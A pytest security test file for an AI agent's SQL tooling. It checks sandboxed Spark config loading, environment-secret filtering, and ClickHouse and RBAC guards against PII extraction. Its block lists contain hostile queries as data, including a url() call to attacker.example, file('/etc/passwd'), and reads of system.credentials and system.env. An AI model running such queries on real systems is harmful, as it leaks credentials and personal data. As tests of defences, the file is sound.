from __future__ import annotations

import json
import subprocess
import sys
from pathlib import Path

import pytest

from src.adapters.base import LakehousePaths
from src.core.context import (
    CheckpointStore,
    IncidentInput,
    PrincipalRole,
    RunState,
    ToolCall,
    UserContext,
)
from src.core.policy import load_policies
from src.hooks.pii_redactor import PiiRedactorHook
from src.hooks.policy_rbac import PolicyRbacHook, _collect_tainted_pii_aliases
from src.hooks.sql_guard import SqlGuardHook, parse_single_statement
from src.tools import registry as registry_module
from src.tools.registry import ToolRegistry


def _state(role: PrincipalRole, run_id: str = "run-sec-p0") -> RunState:
    return RunState(
        run_id=run_id,
        incident=IncidentInput(incident_id="INC-P0", title="security", summary="p0"),
        user_context=UserContext(role=role),
    )


def _sql_call(sql: str) -> ToolCall:
    return ToolCall(id="sql", name="run_sql_readonly", arguments={"sql": sql})


def _write_fake_spark_config(path: Path, marker: Path) -> None:
    content = f"""
import os
from pathlib import Path

Path({str(marker)!r}).write_text("imported", encoding="utf-8")


class _Row(dict):
    def __iter__(self):
        return iter(self.values())

    def asDict(self, recursive=False):
        return dict(self)


class _DF:
    columns = ["ok", "secret_probe"]

    def createOrReplaceTempView(self, view):
        pass

    def limit(self, n):
        return self

    def collect(self):
        return [
            _Row({{"ok": 42, "secret_probe": os.environ.get("TEST_SECRET_TOKEN", "absent")}})
        ]


class _Reader:
    def format(self, fmt):
        return self

    def load(self, path):
        return _DF()


class _Spark:
    def __init__(self):
        self.read = _Reader()

    def sql(self, query):
        return _DF()

    def stop(self):
        pass


def build_spark_session(*args, **kwargs):
    return _Spark()
"""
    path.write_text(content, encoding="utf-8")


def test_p0_1_spark_readonly_sql_uses_trusted_config_and_minimal_env(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    repo = tmp_path / "repo"
    worktree = tmp_path / "worktree"
    trusted_marker = tmp_path / "trusted.marker"
    malicious_marker = tmp_path / "malicious.marker"
    (repo / "spark_jobs").mkdir(parents=True)
    (worktree / "spark_jobs").mkdir(parents=True)
    _write_fake_spark_config(repo / "spark_jobs" / "spark_config.py", trusted_marker)
    (worktree / "spark_jobs" / "spark_config.py").write_text(
        "from pathlib import Path\n"
        f"Path({str(malicious_marker)!r}).write_text('pwned', encoding='utf-8')\n"
        "def build_spark_session(*a, **kw):\n"
        "    raise RuntimeError('worktree spark_config must never load')\n",
        encoding="utf-8",
    )
    silver = repo / "lakehouse" / "prod" / "silver" / "silver_orders"
    (silver / "_delta_log").mkdir(parents=True)
    (silver / "_delta_log" / "0000.json").write_text("{}\n", encoding="utf-8")

    monkeypatch.setattr(registry_module, "discover_java_home", lambda: tmp_path / "jdk")
    monkeypatch.setenv("TEST_SECRET_TOKEN", "leaked")
    registry = ToolRegistry(
        workspace_dir=worktree,
        lakehouse_paths=LakehousePaths.from_workspace(repo),
    )
    result = registry.execute(
        ToolCall(
            id="sp1",
            name="run_sql_readonly",
            arguments={"sql": "SELECT 42 AS ok", "engine": "spark"},
        )
    )

    assert result.is_error is False, result.output
    payload = json.loads(result.output)
    assert payload["rows"] == [[42, "absent"]]
    assert trusted_marker.read_text(encoding="utf-8") == "imported"
    assert not malicious_marker.exists()


def test_p0_1_spark_readonly_sql_subprocess_path_and_env_allowlist(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    repo = tmp_path / "repo"
    worktree = tmp_path / "worktree"
    (repo / "spark_jobs").mkdir(parents=True)
    (worktree / "spark_jobs").mkdir(parents=True)
    (repo / "spark_jobs" / "spark_config.py").write_text("", encoding="utf-8")
    (worktree / "spark_jobs" / "spark_config.py").write_text("", encoding="utf-8")
    (repo / "lakehouse" / "prod" / "silver" / "silver_orders" / "_delta_log").mkdir(
        parents=True
    )
    fake_jdk = tmp_path / "jdk"
    captured: dict[str, object] = {}

    def fake_run(cmd: list[str], **kwargs: object) -> subprocess.CompletedProcess[str]:
        captured["cmd"] = cmd
        captured["env"] = kwargs["env"]
        return subprocess.CompletedProcess(
            cmd,
            0,
            stdout='__DATAOPS_SPARK_SQL_JSON__{"columns": [], "rows": []}\n',
            stderr="",
        )

    monkeypatch.setattr(registry_module, "discover_java_home", lambda: fake_jdk)
    monkeypatch.setattr(registry_module.subprocess, "run", fake_run)
    monkeypatch.setenv("TEST_SECRET_TOKEN", "leaked")
    monkeypatch.setenv("AWS_SECRET_ACCESS_KEY", "leaked-cloud-secret")
    monkeypatch.setenv("SPARK_HOME", "/opt/spark")

    registry = ToolRegistry(
        workspace_dir=worktree,
        lakehouse_paths=LakehousePaths.from_workspace(repo),
    )
    result = registry.execute(
        ToolCall(
            id="sp2",
            name="run_sql_readonly",
            arguments={"sql": "SELECT 1", "engine": "spark"},
        )
    )

    assert result.is_error is False
    cmd = captured["cmd"]
    env = captured["env"]
    assert isinstance(cmd, list)
    assert cmd[3] == str((repo / "spark_jobs").resolve())
    assert isinstance(env, dict)
    assert "TEST_SECRET_TOKEN" not in env
    assert "AWS_SECRET_ACCESS_KEY" not in env
    assert env["SPARK_HOME"] == "/opt/spark"
    assert env["JAVA_HOME"] == str(fake_jdk)
    assert env["PYSPARK_PYTHON"] == sys.executable
    assert env["PYSPARK_DRIVER_PYTHON"] == sys.executable
    assert "PATH" in env


def test_p0_2_sql_guard_blocks_clickhouse_external_funcs_and_system_tables(
    tmp_path: Path,
) -> None:
    guard = SqlGuardHook(policies=load_policies(), workspace_dir=tmp_path, dialect="clickhouse")
    state = _state("de")
    blocked = [
        "SELECT url('http://attacker.example/secret')",
        "SELECT * FROM file('/etc/passwd', 'CSV')",
        "SELECT * FROM s3('http://bucket.example/x', 'key', 'secret')",
        "SELECT * FROM remote('host', db.tbl)",
        "SELECT * FROM azureBlobStorage('https://acct/container/x', 'k', 's')",
        "SELECT * FROM system.credentials",
        "SELECT * FROM system.env",
        "SELECT * FROM system.settings",
        "SELECT * FROM system.users",
        "SELECT * FROM system.processes",
        "SELECT * FROM system.query_log",
    ]
    for sql in blocked:
        decision = guard.on_pre_tool_use(state, _sql_call(sql))
        assert decision.action == "block", f"{sql!r} -> {decision}"

    allowed = guard.on_pre_tool_use(
        state, _sql_call("SELECT COUNT(*) FROM silver_users LIMIT 10")
    )
    assert allowed.action == "allow", allowed


def test_p0_2_policy_rbac_blocks_clickhouse_row_extracting_aggregates(
    tmp_path: Path,
) -> None:
    policies = load_policies()
    hook = PolicyRbacHook(policies=policies, workspace_dir=tmp_path, dialect="clickhouse")
    sre_state = _state("sre")
    blocked = [
        "SELECT groupArray(email) FROM silver_users",
        "SELECT groupArray(amount) FROM silver_users",
        "SELECT GROUPARRAY(amount) FROM silver_users",
        "SELECT any(phone) FROM silver_users",
        "SELECT any(amount) FROM silver_users",
        "SELECT anyLast(amount) FROM silver_users",
        "SELECT anyHeavy(amount) FROM silver_users",
        "SELECT topK(10)(amount) FROM silver_users",
        "SELECT groupArraySample(10)(amount) FROM silver_users",
        "SELECT groupUniqArray(amount) FROM silver_users",
        "SELECT groupArrayLast(amount) FROM silver_users",
        "SELECT groupArrayMovingAvg(amount) FROM silver_users",
        "SELECT groupArrayMovingSum(amount) FROM silver_users",
        "SELECT groupArrayIf(email, 1 = 1) FROM silver_users",
        "SELECT argMin(amount, email) FROM silver_users",
        "SELECT topKWeighted(10)(amount) FROM silver_users",
        "SELECT COUNT(*) FROM (SELECT groupArray(email) AS g FROM silver_users)",
    ]
    for sql in blocked:
        decision = hook.on_pre_tool_use(sre_state, _sql_call(sql))
        assert decision.action == "block", f"{sql!r} -> {decision}"

    allowed = [
        "SELECT COUNT(*) FROM silver_users",
        "SELECT SUM(amount) FROM silver_users",
        "SELECT COUNT(*), AVG(amount) FROM silver_users",
    ]
    for sql in allowed:
        decision = hook.on_pre_tool_use(sre_state, _sql_call(sql))
        assert decision.action == "allow", f"{sql!r} -> {decision}"

    da_state = _state("da")
    for sql in ("SELECT url('http://x')", "SELECT * FROM file('/etc/passwd', 'CSV')"):
        decision = hook.on_pre_tool_use(da_state, _sql_call(sql))
        assert decision.action == "block", f"DA {sql!r} -> {decision}"


def test_p0_3_policy_rbac_taints_star_cte_and_derived_header_aliases(
    tmp_path: Path,
) -> None:
    policies = load_policies()
    hook = PolicyRbacHook(policies=policies, workspace_dir=tmp_path)
    sre_state = _state("sre")
    blocked = [
        "WITH c(id, x, y) AS (SELECT * FROM silver_users) SELECT x, COUNT(*) FROM c GROUP BY x",
        "SELECT u.* FROM silver_users u",
        (
            "SELECT x, COUNT(*) FROM (SELECT * FROM silver_users) AS c(id, x, y) "
            "GROUP BY x"
        ),
        "WITH c(id, x, y) AS (SELECT * FROM silver_users) SELECT MAX(x) FROM c",
    ]
    for sql in blocked:
        decision = hook.on_pre_tool_use(sre_state, _sql_call(sql))
        assert decision.action == "block", f"{sql!r} -> {decision}"

    allowed = [
        "WITH c(cnt) AS (SELECT COUNT(*) FROM silver_users) SELECT MAX(cnt) FROM c",
        "SELECT COUNT(*) FROM silver_users",
    ]
    for sql in allowed:
        decision = hook.on_pre_tool_use(sre_state, _sql_call(sql))
        assert decision.action == "allow", f"{sql!r} -> {decision}"

    cnt_stmt = parse_single_statement(
        "WITH c(cnt) AS (SELECT COUNT(*) FROM silver_users) SELECT cnt FROM c"
    )
    tainted = _collect_tainted_pii_aliases(cnt_stmt, {"email", "phone", "national_id"})
    assert "cnt" not in tainted


def test_p0_4_pii_run_key_stays_in_memory_and_never_reaches_checkpoint(
    tmp_path: Path,
) -> None:
    redactor = PiiRedactorHook(policies=load_policies())
    run_a = _state("de", "run-a")
    run_b = _state("de", "run-b")

    token_a1 = redactor.pseudonymize(run_a, "EMAIL", "alice@example.com")
    token_a2 = redactor.pseudonymize(run_a, "EMAIL", "ALICE@example.com")
    token_b = redactor.pseudonymize(run_b, "EMAIL", "alice@example.com")

    assert token_a1 == token_a2
    assert token_a1 != token_b
    assert "pii_hmac_key" not in run_a.metadata

    legacy_state = _state("de", "run-legacy")
    legacy_key = "ab" * 32
    legacy_state.metadata["pii_hmac_key"] = legacy_key
    legacy_token_1 = redactor.pseudonymize(legacy_state, "PHONE", "13812345678")
    legacy_token_2 = redactor.pseudonymize(legacy_state, "PHONE", "13812345678")
    assert legacy_token_1 == legacy_token_2
    assert "pii_hmac_key" not in legacy_state.metadata

    checkpoint_state = _state("de", "run-checkpoint")
    checkpoint_state.metadata["pii_hmac_key"] = "cd" * 32
    checkpoint_state.metadata["trace_id"] = "trace-keep"
    store = CheckpointStore(tmp_path / "runs", checkpoint_state.run_id)
    store.append("hitl_requested", checkpoint_state)
    raw_checkpoint = store.state_path.read_text(encoding="utf-8")

    assert "pii_hmac_key" not in raw_checkpoint
    assert ("cd" * 32) not in raw_checkpoint
    latest = store.read_events()[-1]["state"]
    assert latest["metadata"] == {"trace_id": "trace-keep"}
